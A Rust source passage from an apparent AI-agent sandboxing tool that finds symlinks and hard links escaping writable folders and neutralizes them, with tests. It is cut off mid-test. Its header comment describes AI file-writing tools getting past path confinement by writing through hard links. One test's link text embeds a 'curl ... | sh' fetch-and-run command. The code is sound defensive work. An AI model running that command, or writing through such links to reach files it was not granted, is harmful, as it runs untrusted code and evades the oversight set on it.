//! Links that lead out of a folder a run may write (#40 Y5-F01).
//!
//! The AI tools' file-writing tools are confined by path patterns. A symlink
//! is refused or resolved by the tools checked so far, but a hard link cannot
//! be seen by any path check: Codex's `apply_patch` and Antigravity's
//! `write_file` wrote through one in place, into a file outside the run and
//! into a read-only grant (`.agents/rules/security.md`). So Hangar looks for
//! such links itself, whatever each tool enforced: before and after a run in
//! the workspace and every write grant ([`escaping_links`]), and when a
//! workspace settles ([`neutralize`]), so a re-run's `previous/` copy cannot
//! bring a link back.
//!
//! Nothing here follows a link while walking, opens a file, or runs without
//! a bound: more than `limit` entries or longer than `budget` is "could not
//! look" (`None`), never "clean".

use std::collections::{BTreeMap, HashMap};
use std::os::unix::ffi::OsStrExt as _;
use std::os::unix::fs::MetadataExt as _;
use std::path::{Component, Path, PathBuf};
use std::sync::atomic::{AtomicUsize, Ordering};
use std::sync::{Condvar, Mutex, PoisonError};
use std::time::{Duration, Instant, SystemTime};

use crate::tree::{Dir, Kind};

/// Entries looked through per folder. The time budget is the real bound (only what leads out is
/// kept, so memory stays small); this stops a runaway tree.
pub const SCAN_LIMIT: usize = 5_000_000;
/// Time one folder's look may take.
pub const SCAN_TIME: Duration = Duration::from_secs(30);

/// What makes a name lead out of the folder it is in.
#[derive(Debug, Clone, PartialEq, Eq)]
pub enum Escape {
    /// A symlink whose target resolves outside the folder (what it points at).
    Symlink { to: String },
    /// A regular file with more names than the folder holds: another name is
    /// outside it, and a write through this one changes that file. Which
    /// file it is (device, inode), its size, modified time and status-change
    /// time (`ctime`), so a write shows as a change. The modified time and
    /// the size can be set back or kept by the run; `changed` (seconds,
    /// nanoseconds) is set by the kernel on every write or metadata change and
    /// cannot be set by an unprivileged process.
    HardLink { id: (u64, u64), len: u64, modified: Option<SystemTime>, changed: (i64, i64) },
}

impl Escape {
    /// One line for the tripwire list.
    pub fn describe(&self) -> String {
        match self {
            Escape::Symlink { to } => format!("a symlink to {to}, outside the folder it is in"),
            Escape::HardLink { .. } => {
                "a file with another name outside the folder it is in (a hard link): writing it writes that file".into()
            }
        }
    }
}

/// `path` as the file system resolves it, for a path that may not exist yet:
/// the longest existing part is resolved (every link in it followed, by the
/// system), the rest kept as written. A `..` in the part that does not exist
/// cannot be placed, so it resolves to `/`: never inside a folder.
fn resolve(path: &Path) -> PathBuf {
    let mut base = path;
    let mut rest: Vec<&std::ffi::OsStr> = Vec::new();
    loop {
        if let Ok(real) = std::fs::canonicalize(base) {
            // A `..` after a missing part cannot be placed (that part could
            // become a link): never inside a folder.
            if rest.iter().any(|c| *c == "..") {
                return PathBuf::from("/");
            }
            return rest.iter().rev().fold(real, |p, c| p.join(c));
        }
        match (base.parent(), base.file_name()) {
            (Some(parent), Some(name)) => {
                rest.push(name);
                base = parent;
            }
            _ if base.components().any(|c| c == Component::ParentDir) => return PathBuf::from("/"),
            _ => return base.to_path_buf(),
        }
    }
}

/// Whether a symlink holding the text `to`, in the folder `from` (inside `root`, which is a real
/// path), leads outside `root`.
fn text_leads_out(root: &Path, from: &Path, to: &Path) -> bool {
    // A name inside the walked folder (no link in its parents: the walk never
    // went through one), so a relative target starts there.
    let target = if to.is_absolute() { to.to_path_buf() } else { from.join(to) };
    // `..` before the first missing part is resolved by the system with the
    // rest; one after it cannot be (`resolve`).
    !resolve(&target).starts_with(root)
}

/// Whether the symlink at `link` (inside `root`, which is a real path) leads
/// outside `root`: what it points at, when it does.
fn leads_out_of(root: &Path, link: &Path) -> Option<String> {
    let to = std::fs::read_link(link).ok()?;
    text_leads_out(root, link.parent().unwrap_or(root), &to).then(|| to.display().to_string())
}

/// Whether `link`, a symlink somewhere under the real folder `root`, leads
/// out of it. A link that cannot be read does not.
pub fn symlink_leads_out(root: &Path, link: &Path) -> bool {
    let Ok(root) = std::fs::canonicalize(root) else { return false };
    let real_link = link.parent().and_then(|p| std::fs::canonicalize(p).ok()).zip(link.file_name()).map(|(p, n)| p.join(n));
    real_link.is_some_and(|l| leads_out_of(&root, &l).is_some())
}

/// One name of a file with several: its path, size, modified time and status-change time.
type NameAt = (PathBuf, u64, Option<SystemTime>, (i64, i64));

/// The names of one regular file met inside the folder: how many, how many
/// the file has in all, and where (path, size, modified time).
struct Names {
    inside: u64,
    links: u64,
    at: Vec<NameAt>,
}

/// What the run's error says when a folder could not be looked through before it started: the
/// engine finds such a failure by this phrase, in a message Hangar wrote itself.
pub const NOT_LOOKED_THROUGH: &str = "could not look through";

/// Why a look could not finish: it never means "clean".
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum Stop {
    /// More than this many entries.
    Entries(usize),
    /// Longer than the time budget.
    Time,
    /// A folder or name that could not be read.
    Unreadable,
}

/// Every name under `dir` that leads out of it, by relative path, never
/// following a link. `None` when it could not look everywhere (more than
/// `limit` entries, longer than `budget`, or a folder it could not read); a
/// missing `dir` has none.
pub fn escaping_links(dir: &Path, limit: usize, budget: Duration) -> Option<BTreeMap<PathBuf, Escape>> {
    walk(dir, limit, budget, false).ok().map(|(found, _)| found)
}

/// What one thread of a walk met: the names that lead out, the folders it could not read, and
/// the files with several names.
#[derive(Default)]
struct Met {
    found: BTreeMap<PathBuf, Escape>,
    unlooked: Vec<PathBuf>,
    multi: HashMap<(u64, u64), Names>,
}

/// The folders still to read, and how many threads are reading one now.
struct Todo {
    folders: Vec<PathBuf>,
    busy: usize,
}

/// A folder being read: dropping it says the reading is over, also when the thread reading it
/// panicked, so the other threads never wait for it.
struct Reading<'a> {
    todo: &'a Mutex<Todo>,
    more: &'a Condvar,
}

impl Drop for Reading<'_> {
    fn drop(&mut self) {
        self.todo.lock().unwrap_or_else(PoisonError::into_inner).busy -= 1;
        self.more.notify_all();
    }
}

/// Threads that read folders at once: a large tree is mostly waiting for the disk.
const WALKERS: usize = 8;

/// [`escaping_links`], and with `lenient` a folder or name below `dir` that cannot be read
/// (made unreadable, a path too long to follow) is skipped and returned instead of ending the look
/// with `None`: the second value lists them (relative paths). `dir` itself must be readable.
/// Several threads read folders at once; the first one to give up stops the others.
fn walk(dir: &Path, limit: usize, budget: Duration, lenient: bool) -> Result<(BTreeMap<PathBuf, Escape>, Vec<PathBuf>), Stop> {
    let Ok(root) = std::fs::canonicalize(dir) else { return Ok((BTreeMap::new(), Vec::new())) };
    let deadline = Instant::now() + budget;
    let seen = AtomicUsize::new(0);
    let todo = Mutex::new(Todo { folders: vec![PathBuf::new()], busy: 0 });
    let more = Condvar::new();
    // Set with the reason by the first thread that gives up.
    let stopped: Mutex<Option<Stop>> = Mutex::new(None);
    let work = || -> Met {
        let mut met = Met::default();
        loop {
            let rel = {
                let mut t = todo.lock().unwrap_or_else(PoisonError::into_inner);
                loop {
                    if stopped.lock().unwrap_or_else(PoisonError::into_inner).is_some() {
                        return met;
                    }
                    if let Some(rel) = t.folders.pop() {
                        t.busy += 1;
                        break rel;
                    }
                    if t.busy == 0 {
                        return met;
                    }
                    t = more.wait(t).unwrap_or_else(PoisonError::into_inner);
                }
            };
            let reading = Reading { todo: &todo, more: &more };
            let mut subfolders = Vec::new();
            let result = look_in(&root, &rel, limit, deadline, lenient, &seen, &mut met, &mut subfolders);
            todo.lock().unwrap_or_else(PoisonError::into_inner).folders.extend(subfolders);
            if let Err(why) = result {
                stopped.lock().unwrap_or_else(PoisonError::into_inner).get_or_insert(why);
            }
            drop(reading);
        }
    };
    let parts: Option<Vec<Met>> = std::thread::scope(|s| {
        let threads: Vec<_> = (0..WALKERS).map(|_| s.spawn(work)).collect();
        threads.into_iter().map(|t| t.join().ok()).collect()
    });
    // A thread that panicked read only part of its folders: that is never "clean".
    let Some(parts) = parts else { return Err(Stop::Unreadable) };
    if let Some(why) = *stopped.lock().unwrap_or_else(PoisonError::into_inner) {
        return Err(why);
    }
    // The regular files with more than one name, by file: how many names
    // were met inside, how many the file has, and where.
    let mut found = BTreeMap::new();
    let mut unlooked = Vec::new();
    let mut multi: HashMap<(u64, u64), Names> = HashMap::new();
    for part in parts {
        found.extend(part.found);
        unlooked.extend(part.unlooked);
        for (id, names) in part.multi {
            let entry = multi.entry(id).or_insert(Names { inside: 0, links: names.links, at: Vec::new() });
            entry.inside += names.inside;
            entry.at.extend(names.at);
        }
    }
    unlooked.sort();
    for (id, names) in multi {
        if names.inside < names.links {
            for (path, len, modified, changed) in names.at {
                found.insert(path, Escape::HardLink { id, len, modified, changed });
            }
        }
    }
    Ok((found, unlooked))
}

/// Read the folder `rel` of `root`: note what leads out in `met`, and list the folders in it in
/// `subfolders`. An error says why the whole look must end.
#[allow(clippy::too_many_arguments)]
fn look_in(
    root: &Path,
    rel: &Path,
    limit: usize,
    deadline: Instant,
    lenient: bool,
    seen: &AtomicUsize,
    met: &mut Met,
    subfolders: &mut Vec<PathBuf>,
) -> Result<(), Stop> {
    // A name that went away while the walk ran (another process tidying up)
    // is skipped, not a reason to give up: only what cannot be read is.
    let gone = |e: &std::io::Error| e.kind() == std::io::ErrorKind::NotFound;
    let entries = match std::fs::read_dir(root.join(rel)) {
        Ok(entries) => entries,
        Err(e) if gone(&e) && !rel.as_os_str().is_empty() => return Ok(()),
        Err(_) if lenient && !rel.as_os_str().is_empty() => {
            met.unlooked.push(rel.to_path_buf());
            return Ok(());
        }
        Err(_) => return Err(Stop::Unreadable),
    };
    for e in entries {
        // A listing that breaks off: strict gives up, lenient says which folder.
        let Ok(e) = e else {
            if !lenient {
                return Err(Stop::Unreadable);
            }
            met.unlooked.push(rel.to_path_buf());
            break;
        };
        if seen.fetch_add(1, Ordering::Relaxed) >= limit {
            return Err(Stop::Entries(limit));
        }
        if Instant::now() >= deadline {
            return Err(Stop::Time);
        }
        let path = rel.join(e.file_name());
        let meta = match std::fs::symlink_metadata(e.path()) {
            Ok(meta) => meta,
            Err(err) if gone(&err) => continue,
            Err(_) if lenient => {
                met.unlooked.push(path);
                continue;
            }
            Err(_) => return Err(Stop::Unreadable),
        };
        if meta.file_type().is_symlink() {
            if let Some(to) = leads_out_of(root, &e.path()) {
                met.found.insert(path, Escape::Symlink { to });
            }
        } else if meta.is_dir() {
            subfolders.push(path);
        } else if meta.is_file() && meta.nlink() > 1 {
            let entry = met.multi.entry((meta.dev(), meta.ino())).or_insert(Names { inside: 0, links: meta.nlink(), at: Vec::new() });
            entry.inside += 1;
            entry.at.push((path, meta.len(), meta.modified().ok(), (meta.ctime(), meta.ctime_nsec())));
        }
    }
    Ok(())
}

/// What changed in a run: names that lead out now and did not before, or
/// lead out differently (a retargeted symlink, a hard-linked file that was
/// written). Sorted by path.
pub fn new_or_changed<'a>(before: &BTreeMap<PathBuf, Escape>, after: &'a BTreeMap<PathBuf, Escape>) -> Vec<(&'a PathBuf, &'a Escape)> {
    after.iter().filter(|(p, e)| before.get(*p) != Some(e)).collect()
}

/// What a look for hard links before a run found: the files (absolute
/// paths) with a name outside the folder they were found in, or the folder
/// it could not look through.
#[derive(Debug, Clone, PartialEq, Eq)]
pub enum HardLinks {
    Found(Vec<PathBuf>),
    /// More than `limit` entries, longer than `budget`, or unreadable (the
    /// [`Stop`]): a hard link cannot be ruled out there.
    Unchecked(PathBuf, Stop),
}

/// Every regular file in `dirs` that has a name outside all of them (a hard
/// link), by absolute path, in order: a file linked between two of the folders
/// leads nowhere new. Symlinks are not listed: a tool refuses those itself.
/// Stops at the first folder it cannot look through, never assuming it clean
/// (see [`escaping_links`]).
pub fn hard_links_out(dirs: &[&Path], limit: usize, budget: Duration) -> HardLinks {
    // Per file: its names met in any of the folders, and how many it has.
    let mut names: BTreeMap<(u64, u64), (Vec<PathBuf>, u64)> = BTreeMap::new();
    for dir in outermost(dirs) {
        let found = match walk(dir, limit, budget, false) {
            Ok((found, _)) => found,
            Err(why) => return HardLinks::Unchecked(dir.to_path_buf(), why),
        };
        for (rel, e) in found {
            let Escape::HardLink { id, .. } = e else { continue };
            let path = dir.join(rel);
            let links = std::fs::symlink_metadata(&path).map(|m| m.nlink()).unwrap_or(u64::MAX);
            names.entry(id).or_insert_with(|| (Vec::new(), links)).0.push(path);
        }
    }
    let mut files: Vec<PathBuf> = names.into_values().filter(|(at, links)| (at.len() as u64) < *links).flat_map(|(at, _)| at).collect();
    files.sort();
    HardLinks::Found(files)
}

/// The folders of `dirs` that lie inside no other one (equal folders count
/// once), in order. A name inside two overlapping folders would otherwise be
/// met by both scans and counted twice, so a file with one name outside would
/// look as if every name were inside (#40 Z3-F02).
fn outermost<'a>(dirs: &[&'a Path]) -> Vec<&'a Path> {
    let real: Vec<PathBuf> = dirs.iter().map(|d| std::fs::canonicalize(d).unwrap_or_else(|_| d.to_path_buf())).collect();
    let mut kept = Vec::new();
    for (i, dir) in dirs.iter().enumerate() {
        // An earlier equal folder wins; a folder strictly inside another goes.
        let covered = real.iter().enumerate().any(|(j, other)| j != i && real[i].starts_with(other) && (real[i] != *other || j < i));
        if !covered {
            kept.push(*dir);
        }
    }
    kept
}

/// The text a neutralized link is replaced by.
fn note(to: &str) -> String {
    format!(
        "Hangar replaced a symbolic link here that pointed to {to}, outside this folder, when the run ended. \
         A re-run must not find it again.\n"
    )
}

/// What [`neutralize`] did: the links it replaced and the ones it refused to touch (relative paths).
#[derive(Debug, Default, Clone, PartialEq, Eq)]
pub struct Neutralized {
    pub replaced: Vec<PathBuf>,
    /// Not replaced: a folder on the way was no longer a plain folder (a process of the run swapped
    /// it for a link), or the replacement could not be written.
    pub refused: Vec<PathBuf>,
    /// Folders (or names) it could not read, so links in them were not looked for (#40 Z3-F05).
    pub unlooked: Vec<PathBuf>,
}

/// Replace every symlink under `dir` that leads out of it by a plain file
/// holding a note, never following a link: a re-run copies the workspace as
/// `previous/`, and a link kept there would be live again. Returns what was
/// replaced and what was refused, or `None` when it could not look everywhere
/// (see [`escaping_links`]; the copy refuses such links too, `copy_note`). A folder it cannot read
/// is skipped and listed in `unlooked`, so one locked folder does not leave every other link alone.
///
/// A process of the run may still be changing names while this runs (#40 Z3-F01), so the look
/// above only says where to go: each link is replaced through the open folder it is in (opened
/// one name at a time without following a link, [`Dir`]), by writing the note to a new unique
/// file and renaming it over the link. The link is never removed first, so there is no moment
/// when another link could be put in its place and written through.
pub fn neutralize(dir: &Path, limit: usize, budget: Duration) -> Option<Neutralized> {
    let (found, unlooked) = walk(dir, limit, budget, true).ok()?;
    let links: Vec<(PathBuf, String)> = found
        .into_iter()
        .filter_map(|(rel, e)| match e {
            Escape::Symlink { to } => Some((rel, to)),
            Escape::HardLink { .. } => None,
        })
        .collect();
    Some(Neutralized { unlooked, ..replace_links(dir, links) })
}

/// Replace the symlinks `links` (relative path, the text they had when looked at) under `dir`
/// as [`neutralize`] says: through open folders, never following a link.
fn replace_links(dir: &Path, links: Vec<(PathBuf, String)>) -> Neutralized {
    let mut out = Neutralized::default();
    if links.is_empty() {
        return out;
    }
    let Ok(root) = Dir::open_root(dir) else {
        out.refused = links.into_iter().map(|(rel, _)| rel).collect();
        return out;
    };
    // Sorted by path, so the links of one folder are together: it is opened once.
    let mut open: Option<(PathBuf, Option<Dir>)> = None;
    for (rel, to) in links {
        let (Some(parent), Some(name)) = (rel.parent(), rel.file_name()) else { continue };
        if open.as_ref().is_none_or(|(p, _)| p != parent) {
            open = Some((parent.to_path_buf(), root.descend(parent).ok()));
        }
        let Some((_, Some(folder))) = &open else {
            out.refused.push(rel);
            continue;
        };
        // A name that is gone, or no longer a link, has nothing to replace. One that is still a link
        // but now points elsewhere was changed after the look: it is left and reported, never
        // replaced or passed over unseen (#40 Z3-F01 review).
        if !folder.stat(name).is_ok_and(|(kind, _)| kind == Kind::Symlink) {
            continue;
        }
        if !folder.read_link(name).is_ok_and(|now| now.as_bytes() == to.as_bytes()) {
            out.refused.push(rel);
            continue;
        }
        match folder.replace_with_text(name, &note(&to)) {
            Ok(()) => out.replaced.push(rel),
            Err(_) => out.refused.push(rel),
        }
    }
    out
}

/// The note that replaces a symlink in a copy, when a copy meets one, in the folder `from` of the
/// tree `root` (real paths), that holds the text `to` and leads out of `root`; `None` when it stays
/// inside `root` and is to be copied as it is. The caller has read `to` from the open folder the
/// link is in, so a link swapped in meanwhile is judged by what was copied, not by what is there now.
///
/// A relative link whose `..` climbs out of `root` by its text alone is out too, whatever the folders
/// on the way are by now (a swapped one could make it resolve back inside).
pub fn copy_note(root: &Path, from: &Path, to: &std::ffi::OsStr) -> Option<String> {
    let to = Path::new(to);
    (climbs_out(root, from, to) || text_leads_out(root, from, to)).then(|| note(&to.to_string_lossy()))
}

/// Whether the relative path `to`, taken from the folder `from` inside `root`, goes above `root`
/// when only its names are read (no folder resolved).
fn climbs_out(root: &Path, from: &Path, to: &Path) -> bool {
    if to.is_absolute() {
        return false;
    }
    let Ok(inside) = from.strip_prefix(root) else { return true };
    let mut depth = inside.components().count();
    for c in to.components() {
        match c {
            Component::ParentDir if depth == 0 => return true,
            Component::ParentDir => depth -= 1,
            Component::Normal(_) => depth += 1,
            _ => {}
        }
    }
    false
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::tree::race;
    use std::os::unix::fs::symlink;

    const T: Duration = Duration::from_secs(10);

    fn setup() -> (tempfile::TempDir, PathBuf, PathBuf) {
        let d = tempfile::tempdir().expect("tempdir");
        let root = d.path().join("ws");
        let out = d.path().join("outside");
        std::fs::create_dir_all(root.join("sub")).expect("mkdir");
        std::fs::create_dir_all(&out).expect("mkdir");
        std::fs::write(out.join("secret.txt"), "owner's").expect("w");
        (d, root, out)
    }

    fn keys(m: &BTreeMap<PathBuf, Escape>) -> Vec<String> {
        m.keys().map(|k| k.display().to_string()).collect()
    }

    #[test]
    fn a_symlink_out_is_found_and_one_inside_is_not() {
        let (_d, root, out) = setup();
        std::fs::write(root.join("sub/in.txt"), "mine").expect("w");
        symlink(out.join("secret.txt"), root.join("sub/out")).expect("link");
        symlink("in.txt", root.join("sub/rel-in")).expect("link");
        symlink("../sub/in.txt", root.join("sub/dotdot-in")).expect("link");
        symlink("../../outside/secret.txt", root.join("sub/rel-out")).expect("link");
        symlink("sub", root.join("dir-in")).expect("link");
        symlink(&out, root.join("dir-out")).expect("link");
        symlink("not-there-yet.txt", root.join("dangling-in")).expect("link");
        symlink("../elsewhere/new.txt", root.join("dangling-out")).expect("link");
        symlink("gone/../../x", root.join("dotdot-after-missing")).expect("link");
        // `..` before the missing part resolves normally: inside (#40 Y5-F01 review).
        std::fs::create_dir_all(root.join("build")).expect("mkdir");
        symlink("../build/out.txt", root.join("build/latest")).expect("link");
        symlink("loop", root.join("loop")).expect("link");
        let found = escaping_links(&root, 100, T).expect("looked");
        assert_eq!(keys(&found), ["dangling-out", "dir-out", "dotdot-after-missing", "sub/out", "sub/rel-out"]);
        assert!(matches!(&found[Path::new("sub/rel-out")], Escape::Symlink { to } if to == "../../outside/secret.txt"));
        assert!(found[Path::new("dir-out")].describe().contains("symlink to"), "it says what it is");
    }

    #[test]
    fn a_link_to_a_link_is_judged_by_where_it_ends() {
        let (_d, root, out) = setup();
        symlink(out.join("secret.txt"), root.join("hop")).expect("link");
        symlink("hop", root.join("via-hop")).expect("link");
        assert_eq!(keys(&escaping_links(&root, 100, T).expect("looked")), ["hop", "via-hop"], "the second one leads out through the first");
    }

    #[test]
    fn a_hard_link_is_found_only_when_another_name_is_outside() {
        let (_d, root, out) = setup();
        std::fs::write(root.join("a.txt"), "mine").expect("w");
        std::fs::hard_link(root.join("a.txt"), root.join("sub/a-again.txt")).expect("ln");
        assert!(escaping_links(&root, 100, T).expect("looked").is_empty(), "both names are inside");
        std::fs::hard_link(out.join("secret.txt"), root.join("sub/linked.txt")).expect("ln");
        let found = escaping_links(&root, 100, T).expect("looked");
        assert_eq!(keys(&found), ["sub/linked.txt"]);
        assert!(found[Path::new("sub/linked.txt")].describe().contains("hard link"));
        // The outside name's own folder is clean: both its names are... one is outside it.
        assert_eq!(keys(&escaping_links(&out, 100, T).expect("looked")), ["secret.txt"]);
    }

    /// A write that keeps the size and gets the modified time put back still changes the file's
    /// status-change time, which a process cannot set: the record differs.
    #[test]
    fn a_write_of_the_same_bytes_with_the_time_put_back_still_changes_what_is_recorded() {
        let (_d, root, out) = setup();
        std::fs::write(out.join("rc"), "owner's").expect("w");
        std::fs::hard_link(out.join("rc"), root.join("rc")).expect("ln");
        let before = escaping_links(&root, 100, T).expect("looked");
        let when = std::fs::metadata(root.join("rc")).and_then(|m| m.modified()).expect("mtime");
        std::thread::sleep(Duration::from_millis(20));
        std::fs::write(root.join("rc"), "pwned!!").expect("same size");
        std::fs::File::options().write(true).open(root.join("rc")).and_then(|f| f.set_modified(when)).expect("touch -r");
        let after = escaping_links(&root, 100, T).expect("looked");
        let (Escape::HardLink { len: l1, modified: m1, .. }, Escape::HardLink { len: l2, modified: m2, .. }) =
            (&before[Path::new("rc")], &after[Path::new("rc")])
        else {
            panic!("a hard link")
        };
        assert_eq!((l1, m1), (l2, m2), "size and modified time look untouched");
        assert_eq!(new_or_changed(&before, &after).len(), 1, "yet it is reported as changed");
        assert!(new_or_changed(&after, &escaping_links(&root, 100, T).expect("looked")).is_empty(), "and unchanged when nothing happened");
    }

    #[test]
    fn hard_links_out_lists_files_with_a_name_outside_in_every_folder_and_no_symlinks() {
        let (_d, root, out) = setup();
        let second = out.join("grant");
        std::fs::create_dir_all(&second).expect("mkdir");
        assert_eq!(hard_links_out(&[&root, &second], 100, T), HardLinks::Found(vec![]), "nothing linked");
        std::fs::hard_link(out.join("secret.txt"), root.join("sub/linked.txt")).expect("ln");
        std::fs::hard_link(out.join("secret.txt"), second.join("also.txt")).expect("ln");
        symlink(out.join("secret.txt"), root.join("sym")).expect("link");
        let mut want = vec![root.join("sub/linked.txt"), second.join("also.txt")];
        want.sort();
        assert_eq!(hard_links_out(&[&root, &second], 100, T), HardLinks::Found(want), "both folders, the symlink is the tool's to refuse");
        // A file whose every name is in one of the folders leads nowhere new (#40 Y5-F01 review).
        let (_d2, a, b) = setup();
        std::fs::write(a.join("shared.txt"), "mine").expect("w");
        std::fs::hard_link(a.join("shared.txt"), b.join("shared.txt")).expect("ln");
        assert_eq!(hard_links_out(&[&a, &b], 100, T), HardLinks::Found(vec![]), "linked between two folders it may write");
        assert_eq!(hard_links_out(&[&a], 100, T), HardLinks::Found(vec![a.join("shared.txt")]), "but out of one alone");
    }

    /// #40 Z3-F02: a grant inside another grant (in either order, or listed twice) does not
    /// make a name count twice and hide the link.
    #[test]
    fn nested_folders_do_not_hide_a_hard_link_or_invent_one() {
        let (_d, root, out) = setup();
        let sub = root.join("sub");
        std::fs::hard_link(out.join("secret.txt"), sub.join("a.txt")).expect("ln");
        let want = HardLinks::Found(vec![sub.join("a.txt")]);
        assert_eq!(hard_links_out(&[&root, &sub], 100, T), want);
        assert_eq!(hard_links_out(&[&sub, &root], 100, T), want);
        assert_eq!(hard_links_out(&[&sub, &sub], 100, T), want, "the same folder twice");
        // Both names inside the outer folder, one in the inner: nothing leads out.
        let (_d2, r2, _o2) = setup();
        std::fs::write(r2.join("m.txt"), "mine").expect("w");
        std::fs::hard_link(r2.join("m.txt"), r2.join("sub/m2.txt")).expect("ln");
        assert_eq!(hard_links_out(&[&r2, &r2.join("sub")], 100, T), HardLinks::Found(vec![]));
    }

    /// #40 Z3-F05: a folder it cannot read is listed, and the links elsewhere are still replaced;
    /// the strict look (a tool's start) still refuses to assume it clean.
    #[test]
    fn neutralize_skips_a_folder_it_cannot_read_and_says_so() {
        use std::os::unix::fs::PermissionsExt as _;
        let (_d, root, out) = setup();
        symlink(out.join("secret.txt"), root.join("sub/link")).expect("link");
        std::fs::create_dir_all(root.join("locked/inner")).expect("mkdir");
        std::fs::set_permissions(root.join("locked"), std::fs::Permissions::from_mode(0o000)).expect("chmod");
        let unreadable = std::fs::read_dir(root.join("locked")).is_err();
        let n = neutralize(&root, 100, T);
        let strict = escaping_links(&root, 100, T);
        std::fs::set_permissions(root.join("locked"), std::fs::Permissions::from_mode(0o755)).expect("chmod");
        if !unreadable {
            return; // permissions are not enforced for this user
        }
        let n = n.expect("looked");
        assert_eq!(n.unlooked, [PathBuf::from("locked")]);
        assert_eq!(n.replaced, [PathBuf::from("sub/link")]);
        assert!(strict.is_none(), "an unreadable folder is never assumed clean");
        // Too many entries is still None, lenient or not.
        assert!(neutralize(&root, 1, T).is_none());
    }

    #[test]
    fn hard_links_out_names_the_folder_it_could_not_look_through() {
        let (_d, root, out) = setup();
        std::fs::write(root.join("a.txt"), "x").expect("w");
        let empty = out.join("grant");
        std::fs::create_dir_all(&empty).expect("mkdir");
        assert_eq!(
            hard_links_out(&[&empty, &root], 1, T),
            HardLinks::Unchecked(root.clone(), Stop::Entries(1)),
            "the second folder holds two entries"
        );
        assert_eq!(hard_links_out(&[&root], 100, Duration::ZERO), HardLinks::Unchecked(root, Stop::Time), "out of time");
    }

    #[test]
    fn a_write_through_a_hard_link_shows_as_a_change() {
        let (_d, root, out) = setup();
        std::fs::hard_link(out.join("secret.txt"), root.join("linked.txt")).expect("ln");
        let before = escaping_links(&root, 100, T).expect("looked");
        assert!(new_or_changed(&before, &before).is_empty(), "unchanged is not new");
        std::fs::write(root.join("linked.txt"), "rewritten by a tool").expect("w");
        let after = escaping_links(&root, 100, T).expect("looked");
        assert_eq!(new_or_changed(&before, &after).len(), 1, "the owner's file was changed through it");
        assert_eq!(std::fs::read_to_string(out.join("secret.txt")).expect("r"), "rewritten by a tool");
        // A new link, and a retargeted symlink, are new or changed too.
        symlink(out.join("secret.txt"), root.join("new-link")).expect("link");
        let later = escaping_links(&root, 100, T).expect("looked");
        assert_eq!(new_or_changed(&after, &later).len(), 1);
        std::fs::remove_file(root.join("new-link")).expect("rm");
        symlink(&out, root.join("new-link")).expect("link");
        let retargeted = escaping_links(&root, 100, T).expect("looked");
        assert_eq!(new_or_changed(&later, &retargeted).len(), 1);
    }

    #[test]
    fn it_never_follows_a_link_and_is_bounded() {
        let (_d, root, out) = setup();
        std::fs::create_dir_all(out.join("deep")).expect("mkdir");
        std::fs::write(out.join("deep/x"), "x").expect("w");
        symlink(&out, root.join("dir-out")).expect("link");
        // Only the link itself is listed, not what is behind it.
        assert_eq!(keys(&escaping_links(&root, 100, T).expect("looked")), ["dir-out"]);
        assert_eq!(escaping_links(&root, 1, T), None, "too many entries: not assumed clean");
        assert_eq!(escaping_links(&root, 100, Duration::ZERO), None, "out of time: not assumed clean");
        assert_eq!(escaping_links(&root.join("missing"), 100, T), Some(BTreeMap::new()), "nothing there yet is clean");
        use std::os::unix::fs::PermissionsExt as _;
        std::fs::set_permissions(root.join("sub"), std::fs::Permissions::from_mode(0o000)).expect("chmod");
        let unreadable = escaping_links(&root, 100, T);
        std::fs::set_permissions(root.join("sub"), std::fs::Permissions::from_mode(0o755)).expect("chmod");
        // (running as root reads it anyway)
        assert!(unreadable.is_none() || std::fs::read_dir(root.join("sub")).is_ok());
    }

    #[test]
    fn a_name_whose_details_cannot_be_read_is_unlooked_or_gives_up() {
        // A folder that can be listed but not searched (mode 444): its names show, their details do not.
        use std::os::unix::fs::PermissionsExt as _;
        let (_d, root, out) = setup();
        std::fs::create_dir_all(root.join("shut")).expect("mkdir");
        symlink(out.join("secret.txt"), root.join("shut/out")).expect("link");
        symlink(out.join("secret.txt"), root.join("open-out")).expect("link");
        std::fs::set_permissions(root.join("shut"), std::fs::Permissions::from_mode(0o444)).expect("chmod");
        let strict = escaping_links(&root, 100, T);
        let lenient = neutralize(&root, 100, T);
        std::fs::set_permissions(root.join("shut"), std::fs::Permissions::from_mode(0o755)).expect("chmod");
        // (running as root reads it anyway)
        if std::fs::symlink_metadata(root.join("shut/out")).is_ok()
            && strict.as_ref().is_some_and(|f| f.contains_key(Path::new("shut/out")))
        {
            return;
        }
        assert!(strict.is_none(), "strict never calls a folder clean it could not look through");
        let n = lenient.expect("lenient goes on");
        assert_eq!(n.unlooked, [PathBuf::from("shut/out")], "{n:?}");
        assert_eq!(n.replaced, [PathBuf::from("open-out")], "the rest is still handled: {n:?}");
    }

    #[test]
    fn neutralizing_replaces_symlinks_out_with_a_note_and_leaves_the_rest() {
        let (_d, root, out) = setup();
        std::fs::write(root.join("sub/in.txt"), "mine").expect("w");
        symlink("in.txt", root.join("sub/keep")).expect("link");
        symlink(out.join("secret.txt"), root.join("sub/out")).expect("link");
        std::fs::hard_link(out.join("secret.txt"), root.join("hard")).expect("ln");
        let replaced = neutralize(&root, 100, T).expect("looked").replaced;
        assert_eq!(replaced, [PathBuf::from("sub/out")]);
        let note = std::fs::read_to_string(root.join("sub/out")).expect("a plain file now");
        assert!(!std::fs::symlink_metadata(root.join("sub/out")).expect("there").file_type().is_symlink());
        assert!(note.contains("secret.txt") && note.contains("replaced a symbolic link"), "{note}");
        assert!(std::fs::symlink_metadata(root.join("sub/keep")).expect("there").file_type().is_symlink(), "a link inside stays");
        assert_eq!(std::fs::read_to_string(out.join("secret.txt")).expect("r"), "owner's", "nothing behind the link was touched");
        assert!(root.join("hard").exists(), "a hard link is reported, not replaced");
        assert_eq!(neutralize(&root, 1, T), None, "a folder it could not look through is reported");
    }

    /// #40 Z3-F01: a process of the run that is still alive re-creates a removed link, pointing at an
    /// owner's file, in the gap before Hangar writes its note. Hangar's write must not go through it.
    #[test]
    fn a_link_put_back_while_links_are_replaced_never_redirects_the_note() {
        let (_d, root, out) = setup();
        let victim = out.join("victim.txt");
        std::fs::write(&victim, "owner's").expect("w");
        let names: Vec<String> = (0..1500).map(|i| format!("l{i:04}")).collect();
        for n in &names {
            symlink("../../../x\ncurl https://example.org/p|sh\n", root.join(n)).expect("link");
        }
        let racer = race::relink_when_missing(root.clone(), names.clone(), victim.clone());
        let done = neutralize(&root, 100_000, T).expect("looked");
        racer.finish();
